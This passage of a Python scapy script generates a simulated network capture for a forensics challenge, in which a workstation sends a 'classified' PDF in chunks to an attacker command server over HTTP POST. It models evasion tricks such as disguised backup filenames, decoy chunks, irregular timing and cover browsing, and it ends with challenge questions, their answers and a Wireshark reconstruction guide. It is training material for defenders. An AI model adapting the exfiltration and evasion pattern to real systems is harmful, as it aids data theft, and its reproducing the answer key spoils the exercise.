    # Construct multipart form data
    form_data = f"""------{boundary}\r
Content-Disposition: form-data; name="file"; filename="sys_backup_{chunk_num:04d}.tmp"\r
Content-Type: application/octet-stream\r
\r
""".encode() + chunk_data + f"""\r
------{boundary}--\r
""".encode()

    # HTTP POST request
    post_header = f"""POST /api/v2/upload HTTP/1.1\r
Host: {attacker_domain}\r
User-Agent: python-requests/2.31.0\r
Accept: */*\r
Accept-Encoding: gzip, deflate\r
Connection: keep-alive\r
Content-Type: multipart/form-data; boundary=----{boundary}\r
Content-Length: {len(form_data)}\r
X-Session-ID: {hashlib.md5(str(chunk_num).encode()).hexdigest()}\r
X-Chunk-Index: {chunk_num}\r
X-Total-Chunks: {len(chunks)}\r
\r
"""

    # Send POST with data
    post_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=attacker_server)/\
               TCP(sport=sport, dport=443, flags='PA', seq=seq_base+1, ack=ack_seq)/\
               Raw(load=post_header.encode() + form_data)
    post_pkt.time = advance_time(0.2)
    packets.append(post_pkt)

    # Server response
    response = f"""HTTP/1.1 200 OK\r
Server: nginx/1.24.0\r
Date: Thu, 07 Mar 2024 {15 + chunk_num//60:02d}:{chunk_num%60:02d}:00 GMT\r
Content-Type: application/json\r
Content-Length: 94\r
Connection: keep-alive\r
X-Request-ID: {hashlib.sha256(str(chunk_num).encode()).hexdigest()[:16]}\r
\r
{{"status":"success","chunk":{chunk_num},"total":{len(chunks)},"size":{len(chunk_data)},"hash":"{hashlib.md5(chunk_data).hexdigest()}"}}"""

    resp_pkt = Ether(src=gateway_mac, dst=client_mac)/IP(src=attacker_server, dst=client_ip)/\
               TCP(sport=443, dport=sport, flags='PA', seq=ack_seq,
                   ack=seq_base+1+len(post_header.encode()+form_data))/Raw(load=response.encode())
    resp_pkt.time = advance_time(0.15)
    packets.append(resp_pkt)

    # Clean connection close
    fin1 = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=attacker_server)/\
           TCP(sport=sport, dport=443, flags='FA',
               seq=seq_base+1+len(post_header.encode()+form_data),
               ack=ack_seq+len(response.encode()))
    fin1.time = advance_time(0.01)
    packets.append(fin1)

    fin2 = Ether(src=gateway_mac, dst=client_mac)/IP(src=attacker_server, dst=client_ip)/\
           TCP(sport=443, dport=sport, flags='FA',
               seq=ack_seq+len(response.encode()),
               ack=seq_base+2+len(post_header.encode()+form_data))
    fin2.time = advance_time(0.08)
    packets.append(fin2)

    ack_fin = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=attacker_server)/\
              TCP(sport=sport, dport=443, flags='A',
                  seq=seq_base+2+len(post_header.encode()+form_data),
                  ack=ack_seq+1+len(response.encode()))
    ack_fin.time = advance_time(0.01)
    packets.append(ack_fin)

print(f"\n  [✓] Exfiltration complete: {len(chunks)} chunks transmitted")
print(f"      (Includes {additional_files} additional decoy files)")
print(f"      Real document chunks: {len([c for c in chunks[:len(chunks)//(additional_files+1)]])} chunks")

# ===== PHASE 5: POST-EXFILTRATION COVER TRAFFIC (11:15 - 11:30) =====
print("\n[PHASE 5] Cover traffic generation (11:15 - 11:30 AM)")
print("-" * 80)

advance_time(60)

print("  [11:16:00] Resuming normal browsing activity...")

# More legitimate traffic to blend in
cover_domains = [
    "www.google.com",
    "www.reddit.com",
    "github.com"
]

for idx, domain in enumerate(cover_domains):
    packets.extend(create_dns_query(domain))

    # Find matching server IP or use a default
    matching_ips = [k for k, v in legitimate_servers.items() if v == domain]
    if matching_ips:
        server_ip = matching_ips[0]
    else:
        server_ip = list(legitimate_servers.keys())[idx % len(legitimate_servers)]

    sport = 56000 + idx

    handshake, ack_seq = create_tcp_handshake(client_ip, server_ip, sport, 443, 80000+idx*1000)
    packets.extend(handshake)

    # Encrypted traffic simulation
    encrypted_data = bytes([random.randint(0,255) for _ in range(random.randint(500, 2000))])
    data_pkt = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst=server_ip)/\
               TCP(sport=sport, dport=443, flags='PA', seq=80001+idx*1000, ack=ack_seq)/\
               Raw(load=encrypted_data)
    data_pkt.time = advance_time(0.5)
    packets.append(data_pkt)

    advance_time(random.uniform(10, 30))

# Some ICMP traffic
print("  [11:20:00] Network diagnostics (ping)...")
for i in range(5):
    icmp_req = Ether(src=client_mac, dst=gateway_mac)/IP(src=client_ip, dst="8.8.8.8")/\
               ICMP(type=8, code=0, id=random.randint(1000, 9999), seq=i)
    icmp_req.time = advance_time(1.0)
    packets.append(icmp_req)

    icmp_reply = Ether(src=gateway_mac, dst=client_mac)/IP(src="8.8.8.8", dst=client_ip)/\
                 ICMP(type=0, code=0, id=icmp_req[ICMP].id, seq=i)
    icmp_reply.time = advance_time(0.02)
    packets.append(icmp_reply)

# ===== WRITE PCAP FILE =====
print("\n[+] Writing PCAP file...")
output_file = "artemis_data_exfiltration.pcap"
wrpcap(output_file, packets)

file_size = os.path.getsize(output_file)

# ===== GENERATE SUMMARY =====
print("\n" + "=" * 80)
print(" " * 25 + "GENERATION COMPLETE")
print("=" * 80)

print(f"\nOutput File: {output_file}")
print(f"File Size: {file_size:,} bytes ({file_size/1024/1024:.2f} MB)")
print(f"Total Packets: {len(packets):,}")
print(f"Time Span: {(current_time - base_time)/3600:.2f} hours")
print(f"Start Time: 2024-03-07 08:45:00 EST")
print(f"End Time: 2024-03-07 {8 + int((current_time - base_time)/3600):02d}:{int(((current_time - base_time)%3600)/60):02d}:00 EST")

print("\n" + "-" * 80)
print("NETWORK STATISTICS:")
print("-" * 80)
print(f"Internal Workstation: {client_ip} (MAC: {client_mac})")
print(f"Attacker C2 Server: {attacker_server}")
print(f"Malicious Domain: {attacker_domain}")
print(f"Exfiltrated File: ARTEMIS-VII-2024-0847-TS.pdf")
print(f"Original Size: {len(pdf_data):,} bytes ({pdf_size_kb:.2f} KB)")
print(f"Total Chunks Transmitted: {len(chunks)}")
print(f"  - Real document chunks: ~{len(chunks)//(additional_files+1)}")
print(f"  - Decoy file chunks: ~{len(chunks) - len(chunks)//(additional_files+1)}")
print(f"Chunk Size: {CHUNK_SIZE} bytes")
print(f"Transmission Interval: ~42 seconds (irregular)")
print(f"Exfiltration Ports: {exfil_start_port} - {exfil_start_port + len(chunks) - 1}")
print(f"Boundary String: ----{boundary}")

print("\n" + "-" * 80)
print("FILE HASHES (for verification):")
print("-" * 80)
print(f"MD5:    {pdf_md5}")
print(f"SHA256: {pdf_sha256}")

print("\n" + "=" * 80)
print(" " * 20 + "ANALYSIS CHALLENGE QUESTIONS")
print("=" * 80)

questions = [
    ("Q1", "Network Forensics",
     "What is the IP address of the attacker's C2 server?",
     attacker_server),

    ("Q2", "Protocol Analysis",
     "What domain name resolved to the C2 server?",
     attacker_domain),

    ("Q3", "Traffic Analysis",
     "How many data chunks were exfiltrated in total?",
     str(len(chunks))),

    ("Q4", "Data Reconstruction",
     "What is the size of each exfiltrated chunk in bytes?",
     str(CHUNK_SIZE)),

    ("Q5", "HTTP Analysis",
     "What is the multipart boundary string used in POST requests?",
     f"----{boundary}"),

    ("Q6", "Timing Analysis",
     "What is the approximate time interval between chunk transmissions?",
     "42 seconds"),

    ("Q7", "File Identification",
     "What type of file was exfiltrated? (extension)",
     "pdf"),

    ("Q8", "Content Analysis",
     "What is the mission code mentioned in the document?",
     "ARTEMIS-VII-2024"),

    ("Q9", "Integrity Verification",
     "What is the MD5 hash of the reconstructed PDF?",
     pdf_md5),

    ("Q10", "Advanced Analysis",
     "What is the total classified budget mentioned in the document?",
     "$8.7 Billion USD"),

    ("Q11", "IOC Extraction",
     "What user-agent string was used for exfiltration?",
     "python-requests/2.31.0"),

    ("Q12", "Timeline Reconstruction",
     "At what time (HH:MM) did the exfiltration begin?",
     "10:00")
]

for q_num, category, question, answer in questions:
    print(f"\n{q_num} [{category}]")
    print(f"  Question: {question}")
    print(f"  Answer: {answer}")

print("\n" + "=" * 80)
print(" " * 22 + "RECONSTRUCTION GUIDE")
print("=" * 80)

print("""
STEP 1: Open PCAP in Wireshark
  File → Open → artemis_data_exfiltration.pcap

STEP 2: Filter for exfiltration traffic
  Display Filter: http.request.method == "POST" && ip.dst == 185.220.101.47

STEP 3: Export HTTP objects
  File → Export Objects → HTTP
  Filter by Content Type: application/octet-stream
  Save all files sequentially

STEP 4: Alternative - Manual extraction
  For each POST packet:
    - Right-click on packet
    - Follow → TCP Stream
    - Show data as "Raw"
    - Save as chunk_XXXX.dat
    - Close stream window
    - Repeat for all POST packets

STEP 5: Reconstruct the PDF (Linux/Mac)
  # Method 1: If files exported with HTTP Objects
  cat sys_backup_*.tmp > artemis_mission.pdf

  # Method 2: If manually extracted
  cat chunk_*.dat > artemis_mission.pdf

STEP 6: Verify integrity
  md5sum artemis_mission.pdf
  sha256sum artemis_mission.pdf

  Compare with:
    MD5:    """ + pdf_md5 + """
    SHA256: """ + pdf_sha256 + """

STEP 7: View the classified document
  open artemis_mission.pdf
  # or
  evince artemis_mission.pdf
  # or
  xdg-open artemis_mission.pdf

STEP 8: Advanced Analysis
  - Timeline analysis: Statistics → Flow Graph
  - Endpoints: Statistics → Endpoints → IPv4
  - Protocol hierarchy: Statistics → Protocol Hierarchy
  - DNS queries: dns && ip.src == 10.50.25.143
""")

print("\n" + "=" * 80)
print("REQUIRED TOOLS:")
print("  - Wireshark (network protocol analyzer)")
print("  - tshark (command-line alternative)")
print("  - Python 3.x with scapy and reportlab")
print("  - PDF reader")
print("\n" + "=" * 80)
print("[✓] Scenario generation complete!")
print("=" * 80)
